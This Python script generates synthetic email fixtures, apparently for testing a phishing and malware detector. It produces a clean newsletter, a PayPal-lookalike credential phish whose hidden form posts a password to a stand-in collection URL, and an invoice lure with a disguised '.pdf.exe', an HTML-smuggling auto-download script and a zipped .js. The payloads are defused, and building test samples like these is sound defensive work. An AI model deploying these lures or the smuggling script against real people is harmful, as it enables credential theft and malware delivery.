"""Regenerate the synthetic .eml fixtures in tests/fixtures/.

All samples are synthetic and defused: domains are fictional or reserved, and
the "executable" payloads are a two-byte MZ header plus filler, not real code.

    python tests/make_fixtures.py
"""

from __future__ import annotations

import io
import zipfile
from email.message import EmailMessage
from pathlib import Path

OUT = Path(__file__).parent / "fixtures"


def credential_phish() -> EmailMessage:
    m = EmailMessage()
    m["Authentication-Results"] = "mx.corp.example; spf=softfail smtp.mailfrom=paypa1-support.com; dkim=none; dmarc=fail header.from=paypa1-support.com"
    m["Received"] = "from mail.paypa1-support.com (unknown [203.0.113.45]) by mx.corp.example"
    m["From"] = '"PayPal Security" <service@paypa1-support.com>'
    m["Reply-To"] = "paypal.resolution.team@gmail.com"
    m["Return-Path"] = "<bounce@mailer-xyz.top>"
    m["To"] = "victim@corp.example"
    m["Subject"] = "Urgent: your account has been suspended"
    m["Message-ID"] = "<20261128.1234@mailer-xyz.top>"
    m["Date"] = "Sat, 28 Nov 2026 09:14:00 +0000"
    m.set_content(
        "Dear customer,\n\nWe detected unusual sign-in activity and your account has been suspended.\n"
        "Please verify your account within 24 hours: http://paypa1-support.com/webscr/login\n"
    )
    m.add_alternative(
        "<html><body><p>Dear customer,</p><p>We detected unusual sign-in activity and your account "
        "has been suspended. Please verify your account within 24 hours.</p>"
        '<p><a href="http://paypa1-support.com/webscr/login">https://www.paypal.com/signin</a></p>'
        '<p><a href="https://bit.ly/3xYzAbC">View recent transactions</a></p>'
        '<form action="http://198.51.100.23/collect.php" method="post"><input type="password" name="p"></form>'
        "</body></html>",
        subtype="html",
    )
    return m


def malware_attachment() -> EmailMessage:
    m = EmailMessage()
    m["Authentication-Results"] = "mx.corp.example; spf=pass smtp.mailfrom=freight-notices.example; dkim=pass; dmarc=pass"
    m["From"] = '"Accounts Payable" <ap@freight-notices.example>'
    m["To"] = "finance@corp.example"
    m["Subject"] = "Overdue invoice INV-88213 - immediate payment required"
    m["Message-ID"] = "<inv88213@freight-notices.example>"
    m.set_content("Hello,\n\nPlease find the overdue invoice attached. Note our new bank details for wire transfer.\n")
    # Defused "executable": MZ header + filler, disguised as a PDF.
    m.add_attachment(b"MZ" + b"\x00" * 62 + b"defused-test-payload", maintype="application",
                     subtype="octet-stream", filename="INV-88213.pdf.exe")
    smuggle = (b"<html><script>var d=atob('UEsDBA==');var b=new Blob([d]);"
               b"var a=document.createElement('a');a.href=URL.createObjectURL(b);a.download='invoice.iso';a.click();</script></html>")
    m.add_attachment(smuggle, maintype="text", subtype="html", filename="remittance.html")
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("Invoice_Details.js", "// defused placeholder\n")
    m.add_attachment(buf.getvalue(), maintype="application", subtype="zip", filename="details.zip")
    return m


def clean_newsletter() -> EmailMessage:
    m = EmailMessage()
    m["Authentication-Results"] = "mx.corp.example; spf=pass smtp.mailfrom=github.com; dkim=pass header.d=github.com; dmarc=pass header.from=github.com"
    m["From"] = '"GitHub" <noreply@github.com>'
    m["To"] = "dev@corp.example"
    m["Subject"] = "Your weekly repository digest"
    m["Message-ID"] = "<digest-42@github.com>"
    m.set_content("Here is what happened in your repositories this week.\nSee https://github.com/notifications for details.\n")
    m.add_alternative(
        '<html><body><p>Here is what happened this week.</p><a href="https://github.com/notifications">github.com/notifications</a></body></html>',
        subtype="html",
    )
    return m


def main() -> None:
    OUT.mkdir(exist_ok=True)
    for name, fn in [("credential_phish", credential_phish), ("malware_attachment", malware_attachment),
                     ("clean_newsletter", clean_newsletter)]:
        (OUT / f"{name}.eml").write_bytes(bytes(fn()))
        print(f"wrote {OUT / name}.eml")


if __name__ == "__main__":
    main()
